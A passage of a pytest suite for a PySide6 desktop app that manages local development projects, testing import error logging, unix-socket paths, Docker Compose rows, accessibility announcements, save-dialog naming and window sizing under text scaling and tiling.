    assert "Profile not loaded" in message, message


@pytest.mark.parametrize("why_not", ["a rescan began", "a bug"])
def test_why_an_import_did_not_run_is_english_in_the_log(
    qtbot, built, tmp_path, caplog, why_not: str
) -> None:
    """LWSM-1672 (24.2). The log took the words the window shows."""

    def ask(_extras) -> bool:
        if why_not == "a bug":
            raise TypeError("a bug")
        window._rescan_in_flight = True
        return True

    source = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], preferences=PROFILE_PREFERENCES
    )
    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(source),
        confirm_profile_preferences=ask,
        apply_profile_extras=lambda *_: "",
    )

    try:
        with marked(None, "Core", "ProjectRow"):
            window._import_action.trigger()
            assert message_of(window).count("«") == 2, message_of(window)
    finally:
        window._rescan_in_flight = False

    assert "the profile could not be imported: " in caplog.text
    assert "«" not in caplog.text


@pytest.mark.parametrize("broken", ["reader", "question"])
def test_an_extras_bug_is_logged_and_named_as_internal(
    qtbot, built, tmp_path, caplog, monkeypatch, broken: str
) -> None:
    """Review 2026-12-07 F8: reading the extras and asking the question sit
    in the menu slot too, which drops what escapes it."""

    def boom(*_args, **_kwargs):
        raise TypeError("a bug, not a bad file")

    seams = ExtrasSeams(answers=(True,))
    seam_kwargs = seams.kwargs()
    if broken == "reader":
        monkeypatch.setattr(profile_module, "read_extras", boom)
    else:
        seam_kwargs["confirm_profile_preferences"] = boom
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], preferences=PROFILE_PREFERENCES
    )
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), **seam_kwargs
    )
    before = controller.records()

    with caplog.at_level(logging.WARNING, logger="lwsm.mainwindow"):
        window._import_action.trigger()

    message = message_of(window)
    assert "Profile not loaded" in message, message
    assert "internal error" in message, message
    assert "a bug, not a bad file" not in message, message
    assert any(r.exc_info and r.exc_info[0] is TypeError for r in caplog.records)
    assert controller.records() == before
    assert seams.applied == []
    assert window._import_action.isEnabled()


# --- LWSM-1020: a project on a unix socket ------------------------------------


def on_socket(name: str = "a", port: int | None = 5005, **changes) -> ProjectRecord:
    return dataclasses.replace(record(name, port), socket_path=SOCKET, **changes)


def test_a_long_socket_path_is_elided_and_widens_no_column(qtbot, built) -> None:
    """The port column is shared by every row, so one long path drawn whole
    would push each row's buttons out of a magnifier's lens. The end is kept,
    since it names the file, and the text size decides the room."""
    from lwsm.ports import PortSnapshot

    window, controller = window_for(
        qtbot, built, [on_socket("a"), record("b", 65535)], FakeProbe()
    )
    window.show()
    controller._on_snapshot(PortSnapshot(frozenset()))
    window._align_columns()
    cell = row_named(window, "a")._port
    plain = row_named(window, "b")._port

    assert cell.text().startswith("…") and cell.text().endswith(".sock"), cell.text()
    assert cell.text_width() == plain.widest_port_line()
    assert cell.fontMetrics().horizontalAdvance(cell.text()) <= cell.width()
    assert SOCKET in cell.toolTip()

    # Not a ratchet: the width asked for is the whole path's every time.
    before = cell.text()
    window._align_columns()
    window._align_columns()
    assert cell.text() == before


@pytest.mark.parametrize(
    ("typed", "stored_path", "message"),
    [
        (None, "/run/before.sock", None),
        ("  /run/new.sock ", "/run/new.sock", "a is tracked by its socket"),
        ("", None, "a is tracked by its port again"),
        (
            "new.sock",
            "/run/before.sock",
            "A socket path starts with / and is at most 107 bytes",
        ),
        (
            "/" + "a" * 107,
            "/run/before.sock",
            "A socket path starts with / and is at most 107 bytes",
        ),
    ],
    ids=["cancelled", "set", "cleared", "relative", "too long"],
)
def test_the_socket_path_is_set_from_the_row_menu(
    qtbot, built, tmp_path, monkeypatch, typed, stored_path, message
) -> None:
    """§ 4.2 of LWSM-1020: one field written and no other, and a path the
    loader would refuse refused before it is saved."""
    saves: list = []
    before = dataclasses.replace(record("a", 3000), socket_path="/run/before.sock")
    window, controller = browser_window(qtbot, built, tmp_path, [before], saves)
    asked: list[tuple[str, str]] = []

    def ask(name: str, current: str) -> str | None:
        asked.append((name, current))
        return typed

    monkeypatch.setattr(window, "_ask_socket_path", ask)
    row_named(window, "a").socket_path_action.trigger()

    assert asked == [("a", "/run/before.sock")]
    assert controller.records()[0] == dataclasses.replace(
        before, socket_path=stored_path
    )
    assert bool(saves) is (stored_path != "/run/before.sock")
    if message is not None:
        assert message_of(window).startswith(message)


def test_the_disclosure_names_the_socket(qtbot, built, monkeypatch) -> None:
    """INV-9 of LWSM-1020, in both dialogs a foreign holder is shown in."""
    from PySide6.QtWidgets import QDialog, QLabel

    from lwsm.service import Holder
    from lwsm.themedialog import QuestionDialog

    window, _ = window_for(
        qtbot, built, [on_socket("a"), record("b", 5006)], FakeProbe()
    )
    seen: list[str] = []

    def confirmed(dialog: QDialog) -> int:
        seen.append(
            dialog.view.toPlainText()
            if isinstance(dialog, QuestionDialog)
            else dialog.findChild(QLabel).text()
        )
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", confirmed)
    tree = _foreign_tree((9999, 1.0))
    for name in ("a", "b"):
        path = Path(f"/srv/{name}")
        window._disclose_dialog(path, Holder(pid=4242))
        for changes in (0, 1, 2):
            window._confirm_tree_dialog(path, tree, changes)

    assert len(seen) == 8
    assert all("a's socket is" in text and "port" not in text for text in seen[:4])
    assert all("b's port is" in text and "socket" not in text for text in seen[4:])


# --- LWSM-1628: a Docker Compose project's row --------------------------------


class _NoChildSupervisor(ManagingSupervisor):
    def compose_up_running(self, project: Path) -> bool:
        return False


@pytest.mark.parametrize(
    ("override", "status"),
    [
        (None, ProjectStatus.RUNNING),
        (8123, ProjectStatus.RUNNING_WRONG_PORT),
    ],
)
def test_a_compose_row_acts_with_no_disclosure(
    qtbot, built, tmp_path, override, status
) -> None:
    """LWSM-1628 § 4.6: its own containers serve it, so nothing about it is a
    stranger's, on the known port and on another. `docker-proxy` is root's, so a
    disclosure could name nobody."""
    folder = tmp_path / "site"
    one = ProjectRecord(
        path=folder, name="site", port=8080, argv=UP, port_override=override
    )
    controller = ProjectController(
        [one],
        FakeProbe(8080, *([override] if override else []), holder=None),
        _NoChildSupervisor(),
        docker=FakeDocker(container(folder)),
    )
    built.append(controller)
    asked: list = []
    opened: list[str] = []
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        disclose=lambda path, holder: asked.append(path) or False,
        open_url=lambda url: opened.append(url.toString()) or True,
    )
    qtbot.addWidget(window)
    controller.poll_once()
    qtbot.waitUntil(lambda: controller.row(folder).status is status, timeout=3000)

    row = window._rows[folder]
    for button in (row.stop_button, row.restart_button, row.open_button):
        assert button.isEnabled()
        assert button.toolTip() == ""
    assert not row.start_button.isEnabled()

    window._open_project(folder)
    stopped: list = []
    controller.stop_project = lambda path, **_: stopped.append(path)
    window._stop_project(folder)

    assert asked == []
    assert opened == ["http://localhost:8080/"]
    assert stopped == [folder]


# --- LWSM-1637: the window under a magnifier ----------------------------------


def test_a_text_size_between_the_steps_leaves_no_step_ticked(
    qtbot, built, app_font
) -> None:
    window, _ = scaled_window(qtbot, built)
    window._text_size_actions[150].trigger()

    window.set_text_scale(130, remember=False)

    ticked = [p for p, a in window._text_size_actions.items() if a.isChecked()]
    assert ticked == []


def test_a_failure_on_a_row_off_the_list_is_said_in_the_strip(
    qtbot, built, spoken
) -> None:
    """The message went onto a row the filter had hidden: nobody saw it."""
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta"], show=True)
    window._filter.setText("alpha")
    beta = window._rows[Path("/srv/beta")]
    assert beta.isHidden()

    window._report_failure(Path("/srv/beta"), "the port table cannot be read")
    assert message_of(window) == "beta: the port table cannot be read"
    assert spoken == [message_of(window)], "said twice, or not at all"

    window._report_failure(Path("/srv/beta"), "could not stop beta: refused")
    assert message_of(window) == "could not stop beta: refused"

    window._filter.setText("")
    assert beta._error is not None
    assert beta._error.text() == "could not stop beta: refused"

    window.set_status_message("")
    window._report_failure(Path("/srv/alpha"), "cannot start alpha")
    assert message_of(window) == "", "a row on screen says it itself"


def test_a_start_up_offer_is_said_once(qtbot, built, release_key, spoken) -> None:
    """Shown in the strip alone, it was never heard. A check the user asked for
    opens the update window, which says it."""
    window = _update_window(qtbot, built)

    _offer(window, (0, 6, 0))
    assert spoken == ["Version 0.6.0 is available."]

    window._show_update_offer()  # a language change
    assert len(spoken) == 1


@pytest.mark.parametrize(
    ("typed", "written"),
    [
        ("profile-2026.12", "profile-2026.12.json"),
        ("mine.JSON", "mine.JSON"),
        ("mine.json", "mine.json"),
    ],
)
def test_a_saved_name_always_ends_as_the_import_dialog_lists_it(
    qtbot, built, tmp_path, typed: str, written: str
) -> None:
    """A dot in the name counted as a suffix, and Import then hid the file."""
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_save=str(tmp_path / typed)
    )
    window._export_action.trigger()
    assert [path.name for path in tmp_path.iterdir()] == [written]
    (tmp_path / written).unlink()

    seams = ThemeSeams(tmp_path / "themes", to_save=str(tmp_path / typed))
    own_theme_window(qtbot, built, seams)._save_theme_action.trigger()
    assert (tmp_path / written).is_file()


@pytest.mark.parametrize("answer", ["yes", "no", "nothing-there"])
def test_the_save_dialog_asks_about_the_name_it_really_writes(
    qtbot, built, tmp_path, monkeypatch, answer: str
) -> None:
    """Qt's own overwrite question is about the name as typed."""
    from PySide6.QtWidgets import QFileDialog, QMessageBox

    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    typed = str(tmp_path / "profile-2026.12")
    if answer != "nothing-there":
        Path(typed + ".json").write_text("old", encoding="utf-8")
    opened: list[int] = []
    asked: list[str] = []

    def exec_chooser(self) -> int:
        opened.append(1)
        done = QFileDialog.DialogCode
        return done.Accepted if len(opened) == 1 else done.Rejected

    def exec_question(self) -> int:
        asked.append(self.text())
        assert self.defaultButton() is self.button(QMessageBox.StandardButton.No)
        buttons = QMessageBox.StandardButton
        return buttons.Yes if answer == "yes" else buttons.No

    monkeypatch.setattr(QFileDialog, "exec", exec_chooser)
    monkeypatch.setattr(QFileDialog, "selectedFiles", lambda self: [typed])
    monkeypatch.setattr(QMessageBox, "exec", exec_question)

    chosen = window._pick_json_to_save("Export", typed, "Profiles (*.json)")

    assert chosen == (None if answer == "no" else typed + ".json")
    assert len(asked) == (0 if answer == "nothing-there" else 1)
    assert all("profile-2026.12.json" in text for text in asked)
    assert len(opened) == (2 if answer == "no" else 1), "No did not ask again"
    # Each was the window's child, kept until it closed (LWSM-1640, 16.3).
    QApplication.sendPostedEvents(None, QEvent.Type.DeferredDelete)
    assert window.findChildren(QFileDialog) == []


@pytest.mark.parametrize(
    "ask",
    [
        lambda window, name: window._ask_port(name, "", ""),
        lambda window, name: window._ask_socket_path(name, ""),
        lambda window, name: window._ask_health_page(name, "/up"),
    ],
    ids=["port", "socket", "health-page"],
)
def test_a_name_holding_markup_is_not_drawn_in_a_question(qtbot, built, ask) -> None:
    """A folder's name chose what the dialog appeared to say."""
    from PySide6.QtCore import QTimer
    from PySide6.QtWidgets import QDialog, QLabel

    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    seen: list[tuple[str, Qt.TextFormat]] = []

    def look() -> None:
        dialog = QApplication.activeModalWidget()
        assert isinstance(dialog, QDialog)
        seen.extend((x.text(), x.textFormat()) for x in dialog.findChildren(QLabel))
        dialog.accept()

    QTimer.singleShot(0, look)
    answer = ask(window, "<h1>Safe</h1>")

    assert answer is not None
    assert [text_format for _, text_format in seen] == [Qt.TextFormat.PlainText]
    assert "<h1>Safe</h1>" in seen[0][0]


def test_tab_leaves_the_table_of_processes(qtbot, built, monkeypatch) -> None:
    """Tab went from cell to cell and round again, never on to the buttons."""
    from PySide6.QtWidgets import QDialog, QPushButton, QTableWidget

    from lwsm.foreign import Member, Tree

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    landed: list[object] = []

    def fake_exec(dialog) -> int:
        dialog.show()
        table = dialog.findChild(QTableWidget)
        table.setFocus()
        for _ in range(2):
            qtbot.keyClick(dialog.focusWidget(), Qt.Key.Key_Tab)
            landed.append(dialog.focusWidget())
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", fake_exec)
    member = Member(pid=9999, started=0.0, exe="/usr/bin/node", cmdline="node a")

    window._confirm_tree_dialog(
        Path("/srv/a"), Tree(members=(member,), handles=()), False
    )

    assert all(isinstance(widget, QPushButton) for widget in landed), landed


def test_reading_the_first_run_list_for_long_is_not_a_dead_folder(
    qtbot, built, tmp_path, monkeypatch, spoken
) -> None:
    """The merge had ended, but its give-up timer ran on under the open list."""
    monkeypatch.setattr(mainwindow, "MERGE_GIVE_UP_MS", 300)

    def read_slowly(records, _skipped):
        qtbot.wait(500)
        return records

    window, controller = rescan_window(
        qtbot,
        built,
        [],
        tmp_path,
        two_project_scan(tmp_path),
        confirm_first_run=read_slowly,
    )
    window._rescan_button.click()
    qtbot.waitUntil(lambda: bool(controller.rows()), timeout=5000)

    assert not [text for text in spoken if "gave up" in text]
    assert "Listed 2 of 2 projects" in message_of(window)
    window.shutdown()


def test_an_import_being_applied_is_not_given_up_on(
    qtbot, built, tmp_path, monkeypatch, spoken
) -> None:
    """The same timer, under a question the import's own preferences raise."""
    monkeypatch.setattr(mainwindow, "MERGE_GIVE_UP_MS", 50)
    window, _ = profile_window(qtbot, built, two_rows(), tmp_path)

    def apply_slowly(*_args) -> tuple[str, bool]:
        qtbot.wait(200)
        return "imported", True

    monkeypatch.setattr(window, "_apply_merge", apply_slowly)
    window._rescan_in_flight = True
    window._watch_merge("import")

    merged = types.SimpleNamespace(counts={})
    window._on_import_done(mergetask.Imported(merged, {}))

    assert spoken == ["imported"]


def test_the_smallest_window_follows_the_rows_a_rescan_brings(
    qtbot, built, big_screen
) -> None:
    """A long name found by a rescan made the row wider than the window, with
    its buttons cut off and no way to scroll to them."""
    window = geometry_window(qtbot, built, [record("a", 5005)])
    before = window.minimumWidth()

    window._controller.set_records(
        [record("a", 5005), record("customer-dashboard-frontend-v2", 5006)]
    )
    qtbot.waitUntil(lambda: window.minimumWidth() > before, timeout=2000)
    QApplication.processEvents()
    room = window._scroll.viewport().width()
    assert window._rows_host.sizeHint().width() <= room, "the row is still cut off"

    window._controller.set_records([record("a", 5005)])
    qtbot.waitUntil(lambda: window.minimumWidth() <= before, timeout=2000)


def test_an_abandoned_signaller_is_never_freed_on_its_worker(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """Freeing a QObject on a pool thread can deadlock (LWSM-1580). After a
    give-up the stuck task held the last reference to its signaller."""
    monkeypatch.setattr(mainwindow, "MERGE_GIVE_UP_MS", 100)
    release = threading.Event()
    freed_on: list[int] = []
    window = blocking_rescan_window(qtbot, built, tmp_path, [], release)
    for signals in (window._rescan_signals, window._import_signals):
        signals.destroyed.connect(
            lambda: freed_on.append(threading.get_ident()),
            Qt.ConnectionType.DirectConnection,
        )
    del signals
    try:
        window._rescan_button.click()
        qtbot.waitUntil(lambda: not window._rescan_in_flight, timeout=3000)
        release.set()
        assert wait_for_abandoned_pools(5000) == 0
        qtbot.wait(1)

        assert set(freed_on) <= {threading.get_ident()}, "freed on the pool thread"
        assert len(freed_on) == 2, "a reaped pool's signallers were kept for ever"
    finally:
        release.set()
        window.shutdown()
        assert wait_for_abandoned_pools(5000) == 0


def test_stop_all_does_not_say_who_started_what_it_leaves(
    qtbot, built, monkeypatch
) -> None:
    """A systemd service started from this app is left running too, so "this
    app did not start them" was untrue of it."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    asked: list[str] = []
    monkeypatch.setattr(
        mainwindow, "_answered", lambda box: asked.append(box.view.toPlainText()) or 0
    )

    window._confirm_stop_all_dialog(["mine"], ["a-service"])

    assert "did not start" not in asked[0]
    assert "keep running" in asked[0] and "a-service" in asked[0]


# --- LWSM-1637: the window keeps the size the user gave it -------------------


def show_views(window: MainWindow, monkeypatch, *views) -> None:
    """Have the window render these rows, as a poll does."""
    monkeypatch.setattr(window._controller, "rows", lambda: list(views))
    window._controller.projects_changed.emit()


def widen_names(qtbot, window: MainWindow) -> None:
    """A project joins whose name makes every row wider."""
    window._controller.set_records(
        [record("a", 5005), record("customer-dashboard-frontend-v2", 5006)]
    )
    qtbot.wait(30)


# Every wording a start goes through, and the health answer that follows it.
STARTING_VIEWS = (
    {"status": ProjectStatus.STARTING, "starting_for": 1.0},
    {
        "status": ProjectStatus.STARTING,
        "starting_for": 12.0,
        "usual_start_seconds": 30,
    },
    {
        "status": ProjectStatus.STARTING,
        "starting_for": 3599.0,
        "usual_start_seconds": 3600,
    },
    {
        "status": ProjectStatus.STARTING,
        "starting_for": 120.0,
        "usual_start_seconds": 30,
    },
    {"status": ProjectStatus.RUNNING_WRONG_PORT},
    {"status": ProjectStatus.RUNNING},
    {"status": ProjectStatus.RUNNING, "health": controller_module.HealthAnswer(None)},
    {"status": ProjectStatus.FAILED},
)


@pytest.mark.parametrize("scale", [100, 200])
@pytest.mark.parametrize("size", [None, (640, 480)], ids=["first run", "remembered"])
def test_the_window_keeps_its_size_while_a_project_starts(
    qtbot, built, app_font, monkeypatch, big_screen, scale, size
) -> None:
    """The state text grew the column, the column the size floor, and the floor
    the window, at every poll; it stayed that wide."""
    window = geometry_window(
        qtbot,
        built,
        [record("a", 5005), record("b", 6006)],
        text_scale=scale,
        size=size,
    )
    qtbot.wait(30)
    first, second = window._controller.rows()

    def measured() -> tuple[int, ...]:
        return (*window.size().toTuple(), *window.minimumSize().toTuple())

    before = measured()
    for change in STARTING_VIEWS:
        view = dataclasses.replace(first, **change)
        show_views(window, monkeypatch, view, second)
        qtbot.wait(30)
        assert measured() == before, f"moved at {projectrow.state_text(view)!r}"
        assert window._scroll.horizontalScrollBar().maximum() == 0


@pytest.mark.parametrize("usual", [None, 30])
def test_the_buttons_stay_put_as_the_starting_count_grows(
    qtbot, built, monkeypatch, big_screen, usual
) -> None:
    """Each digit the count gained moved every row's buttons, under a pointer
    on its way to Stop."""
    window = geometry_window(qtbot, built, [record("a", 5005), record("b", 6006)])
    first, second = window._controller.rows()
    places = {}
    for seconds in (0.0, 9.0, 10.0, 29.0, 31.0, 46.0, 100.0, 999.0):
        view = dataclasses.replace(
            first,
            status=ProjectStatus.STARTING,
            starting_for=seconds,
            usual_start_seconds=usual,
        )
        show_views(window, monkeypatch, view, second)
        qtbot.wait(5)
        row = window._rows[first.path]
        places[seconds] = row.stop_button.x()
        shown = row.fontMetrics().horizontalAdvance(row._state.text())
        assert shown <= row._state.width(), "the state text is cut"

    assert len(set(places.values())) == 1, places


def test_a_window_the_app_widened_goes_back_to_the_users_size(
    qtbot, built, monkeypatch, big_screen
) -> None:
    window = geometry_window(qtbot, built, [record("a", 5005)])
    window.resize(window.minimumWidth() + 10, window.height() + 40)
    chosen = window.size()

    widen_names(qtbot, window)
    assert window.width() > chosen.width(), "the new row is cut off"
    assert window.height() == chosen.height()
    window._controller.set_records([record("a", 5005)])
    qtbot.wait(30)

    assert window.size() == chosen


def test_a_size_the_user_chose_after_the_app_widened_it_stays(
    qtbot, built, monkeypatch, big_screen
) -> None:
    window = geometry_window(qtbot, built, [record("a", 5005)])
    widen_names(qtbot, window)
    window.resize(window.width() + 50, window.height() + 40)
    chosen = window.size()

    window._controller.set_records([record("a", 5005)])
    qtbot.wait(30)

    assert window.size() == chosen


def test_the_saved_size_is_the_users_and_not_the_one_the_app_widened(
    qtbot, built, monkeypatch, big_screen
) -> None:
    saved: list[Rect] = []
    window = geometry_window(
        qtbot,
        built,
        [record("a", 5005)],
        size=(500, 480),
        save_geometry=lambda rect, *_rest: saved.append(rect),
    )
    qtbot.wait(30)
    assert window.width() > 500, "nothing was widened"

    window.close()

    assert (saved[-1].width, saved[-1].height) == (500, 480)


def test_the_log_panel_s_own_room_is_kept_when_the_floor_falls(
    qtbot, built, monkeypatch, big_screen
) -> None:
    """Opening it is the user's request, so the height it added is theirs."""
    window = geometry_window(qtbot, built, [record("a", 5005)], size=(500, 200))
    qtbot.wait(30)
    monkeypatch.setattr(
        window._controller,
        "log_source",
        lambda path: controller_module.LogSource(file=Path("/srv/x.log")),
    )
    monkeypatch.setattr("lwsm.logbuffer.LogFeed.start", lambda self: None)
    before = window.height()
    assert before > 200, "nothing was made taller"
    window.show_output(window._controller.rows()[0].path)
    opened = window.height()
    assert opened > before

    widen_names(qtbot, window)

    assert window.height() == opened


def with_log(monkeypatch, window: MainWindow) -> Path:
    """The first row's path, whose log panel opens on a file that is not read."""
    monkeypatch.setattr(
        window._controller,
        "log_source",
        lambda path: controller_module.LogSource(file=Path("/srv/x.log")),
    )
    monkeypatch.setattr("lwsm.logbuffer.LogFeed.start", lambda self: None)
    return window._controller.rows()[0].path


def test_closing_the_log_panel_gives_its_room_back(
    qtbot, built, monkeypatch, big_screen
) -> None:
    """Each opening made the window taller, up to the whole screen, and that was
    saved as the user's size."""
    saved: list[Rect] = []
    window = geometry_window(
        qtbot,
        built,
        [record("a", 5005)],
        size=(900, 500),
        save_geometry=lambda rect, *_rest: saved.append(rect),
    )
    path = with_log(monkeypatch, window)

    for _ in range(3):
        window.show_output(path)
        assert window.height() > 500
        window._log_panel.close_panel()
        assert window.size() == QSize(900, 500)

    window.show_output(path)
    window.close()
    assert (saved[-1].width, saved[-1].height) == (900, 500)


def test_the_log_panel_takes_nothing_from_a_size_the_user_gave_it(
    qtbot, built, monkeypatch, big_screen
) -> None:
    """Each side by itself: a wider window still gives the panel's height back."""
    window = geometry_window(qtbot, built, [record("a", 5005)], size=(900, 500))
    path = with_log(monkeypatch, window)

    window.show_output(path)
    window.resize(window.width(), window.height() + 60)
    chosen = window.size()
    window._apply_size_floor()
    assert window.size() == chosen, "the panel's room was added twice"
    window._log_panel.close_panel()
    assert window.size() == chosen

    window.show_output(path)
    window.resize(1000, window.height())
    window._log_panel.close_panel()
    assert window.size() == QSize(1000, chosen.height())


def test_a_window_as_wide_as_a_small_screen_still_grows_for_the_log(
    qtbot, built, monkeypatch
) -> None:
    """Its width alone was taken for tiling, and the log panel was crushed."""
    from PySide6.QtGui import QScreen

    room = QRect(0, 0, 1000, 900)
    monkeypatch.setattr(QScreen, "availableGeometry", lambda _screen: room)
    window = geometry_window(qtbot, built, [record("a", 5005)], size=(990, 300))
    path = with_log(monkeypatch, window)
    before = window.height()

    window.show_output(path)
    assert before < window.height() <= room.height()

    window._log_panel.close_panel()
    assert window.height() == before


def test_a_window_tiled_with_its_log_open_gives_the_room_back_later(
    qtbot, built, monkeypatch
) -> None:
    from PySide6.QtGui import QScreen

    room = QRect(0, 0, 1900, 1000)
    monkeypatch.setattr(QScreen, "availableGeometry", lambda _screen: room)
    window = geometry_window(qtbot, built, [record("a", 5005)], size=(900, 500))
    path = with_log(monkeypatch, window)
    window.show_output(path)
    opened = window.size()

    window.resize(950, 990)
    window._log_panel.close_panel()
    assert window.size() == QSize(950, 990)
    # Let go of, a tiled window goes back to the size it had.
    window.resize(opened)
    qtbot.wait(30)

    assert window.size() == QSize(900, 500)


@pytest.mark.parametrize("held", ["untouched", "sized", "maximised"])
def test_the_first_project_leaves_a_window_the_user_sized(
    qtbot, built, big_screen, held
) -> None:
    window = geometry_window(qtbot, built, [])
    if held == "sized":
        window.resize(1100, 700)
    elif held == "maximised":
        window.setWindowState(Qt.WindowState.WindowMaximized)
    qtbot.wait(30)
    was = window.size()

    found = [record(name, 5005 + n) for n, name in enumerate("abcdefgh")]
    window._controller.set_records(found)
    qtbot.wait(30)

    assert rows_of(window)
    if held == "untouched":
        was = geometry_window(qtbot, built, found).size()
        assert was.height() > window.minimumHeight()
    assert window.size() == was
    assert window.minimumWidth() > 300, "the floor was left out"


def test_a_window_that_starts_maximised_is_bounded_by_its_own_screen(
    qtbot, built, app_font, monkeypatch
) -> None:
    """It is never placed, so the screen its position names stayed the one that
    bounded it, all session."""

    class Big:
        def availableGeometry(self) -> QRect:
            return QRect(1920, 0, 3840, 2160)

    monkeypatch.setattr(
        mainwindow.QApplication, "screenAt", staticmethod(lambda _point: Big())
    )
    controller = build_controller(built, [record("a", 5005)], FakeProbe(5005))
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        text_scale=200,
        position=(2000, 100),
        size=(905, 505),
        maximized=True,
    )
    qtbot.addWidget(window)
    # Started in the tray, it is measured before it is shown.
    qtbot.wait(30)
    assert window.minimumWidth() > 800

    window.show()
    qtbot.wait(30)

    room = window.screen().availableGeometry()
    assert window._bounded_to_screen(QSize(3000, 1800)) == room.size()
    assert window.minimumWidth() <= room.width()


@pytest.mark.parametrize("rows", ["none", "at the start", "later"])
def test_a_size_too_big_for_this_screen_is_still_the_users(qtbot, built, rows) -> None:
    """One start on a laptop, with the big monitor away, wrote the laptop's size
    over it."""
    saved: list[Rect] = []
    window = geometry_window(
        qtbot,
        built,
        [record("a", 5005)] if rows == "at the start" else [],
        size=oversized(),
        save_geometry=lambda rect, *_rest: saved.append(rect),
    )
    if rows == "later":
        window._controller.set_records([record("a", 5005)])
    qtbot.wait(30)
    room = window.screen().availableGeometry()
    assert window.height() <= room.height()

    window.close()
    assert (saved[-1].width, saved[-1].height) == oversized()

    window.show()
    window.resize(room.width() - 1, room.height() - 60)
    window.close()
    assert (saved[-1].width, saved[-1].height) == window.size().toTuple()


def test_a_window_bigger_than_its_screen_is_not_cut_to_it(
    qtbot, built, monkeypatch, big_screen
) -> None:
    """The user made it so, or moved it there: neither the move nor the log
    panel makes it smaller."""
    from PySide6.QtGui import QScreen

    window = geometry_window(qtbot, built, [record("a", 5005)], size=(1000, 600))
    path = with_log(monkeypatch, window)
    small = QRect(0, 0, 800, 420)
    monkeypatch.setattr(QScreen, "availableGeometry", lambda _screen: small)
    window.windowHandle().screenChanged.emit(window.screen())
    qtbot.wait(30)
    assert window.size() == QSize(1000, 600)

    window.show_output(path)

    assert window.size() == QSize(1000, 600)


def test_only_the_screen_the_window_is_on_is_followed(
    qtbot, built, monkeypatch
) -> None:
    class Screen(QObject):
        availableGeometryChanged = Signal(QRect)

    window = geometry_window(qtbot, built, [record("a", 5005)])
    qtbot.wait(30)
    measured: list[str] = []
    monkeypatch.setattr(window, "_apply_size_floor", lambda: measured.append("floor"))
    before, now = Screen(), Screen()
    window._on_screen_changed(before)
    window._on_screen_changed(now)
    qtbot.wait(5)
    measured.clear()

    before.availableGeometryChanged.emit(QRect(0, 0, 9, 9))
    qtbot.wait(5)
    assert not measured
    now.availableGeometryChanged.emit(QRect(0, 0, 9, 9))
    qtbot.wait(5)
    assert measured


def test_the_smallest_height_is_measured_from_a_plain_row(
    qtbot, built, monkeypatch, big_screen
) -> None:
    """A first row with an error, a button and a health answer under it counted
    three times over, so the window could not be made short."""
    window = geometry_window(qtbot, built, [record("a", 5005), record("b", 6006)])
    qtbot.wait(30)
    plain = window.minimumHeight()
    first, second = window._controller.rows()
    failed = dataclasses.replace(first, status=ProjectStatus.FAILED)
    show_views(window, monkeypatch, failed, second)
    row = window._rows[first.path]
    row.show_error("It stopped as soon as it started. " * 12)
    qtbot.wait(30)
    assert row.sizeHint().height() > 2 * window._rows[second.path].sizeHint().height()

    # Another name, so the floor is measured again.
    show_views(window, monkeypatch, dataclasses.replace(failed, name="c"), second)
    qtbot.wait(30)

    assert window.minimumHeight() == plain


def test_the_floor_never_exceeds_the_screen_and_every_row_can_still_be_read(
    qtbot, built, app_font, monkeypatch
) -> None:
    """Bounded, the rows no longer fit, so the list scrolls sideways; moving to
    a row still starts at its state and name."""
    from PySide6.QtGui import QScreen

    small = QRect(0, 0, 700, 420)
    monkeypatch.setattr(QScreen, "availableGeometry", lambda _screen: small)
    window = geometry_window(
        qtbot, built, [record("a", 5005), record("b", 6006)], text_scale=200
    )
    qtbot.wait(30)
    assert window.minimumWidth() <= small.width()
    assert window.minimumHeight() <= small.height()
    assert window.width() <= small.width() and window.height() <= small.height()

    bar = window._scroll.horizontalScrollBar()
    needed = window._rows_host.minimumSizeHint().width()
    assert bar.maximum() + window._scroll.viewport().width() >= needed
    first, second = rows_of(window)
    first.open_button.setEnabled(True)
    window._scroll.ensureWidgetVisible(first.open_button)
    assert bar.value() > 0

    window._reveal(second)
    assert bar.value() == 0
    first.open_button.setFocus()
    window._scroll.ensureWidgetVisible(first.open_button)
    qtbot.keyClick(first.open_button, Qt.Key.Key_Tab)
    assert window.focusWidget() is second
    assert bar.value() == 0, "Tab to a row showed only its end"


@pytest.mark.parametrize("held", ["maximised", "left half", "bottom half", "quarter"])
def test_a_maximised_or_tiled_window_is_never_resized(
    qtbot, built, app_font, monkeypatch, held
) -> None:
    from PySide6.QtGui import QScreen

    room = QRect(0, 0, 1000, 900)
    monkeypatch.setattr(QScreen, "availableGeometry", lambda _screen: room)
    window = geometry_window(qtbot, built, [record("a", 5005)])
    qtbot.wait(30)
    normal = window.size()
    window.setMinimumSize(0, 0)
    sizes = {
        # A tiled window's own height leaves out its title bar.
        "left half": (500, 875),
        "bottom half": (1000, 425),
        "quarter": (500, 425),
    }
    if held == "maximised":
        window.setWindowState(Qt.WindowState.WindowMaximized)
        qtbot.wait(30)
    else:
        window.resize(*sizes[held])
    qtbot.wait(30)
    was = window.size()
    assert held == "maximised" or (was.width(), was.height()) == sizes[held]

    # At 200 % text the floor is wider than each of these.
    window.set_text_scale(200, remember=False)
    qtbot.wait(30)
    assert window.size() == was

    window.set_text_scale(100, remember=False)
    qtbot.wait(30)
    assert window.size() == was
    if held == "maximised":
        window.setWindowState(Qt.WindowState.WindowNoState)
    window.resize(normal.width() - 60, normal.height() + 30)
    qtbot.wait(30)
    assert window.width() >= normal.width(), "the floor never came back"


def test_a_filter_that_hides_every_row_does_not_lose_the_floor(
    qtbot, built, monkeypatch, big_screen
) -> None:
    window = geometry_window(qtbot, built, [record("a", 5005)])
    qtbot.wait(30)
    before = window.minimumWidth()
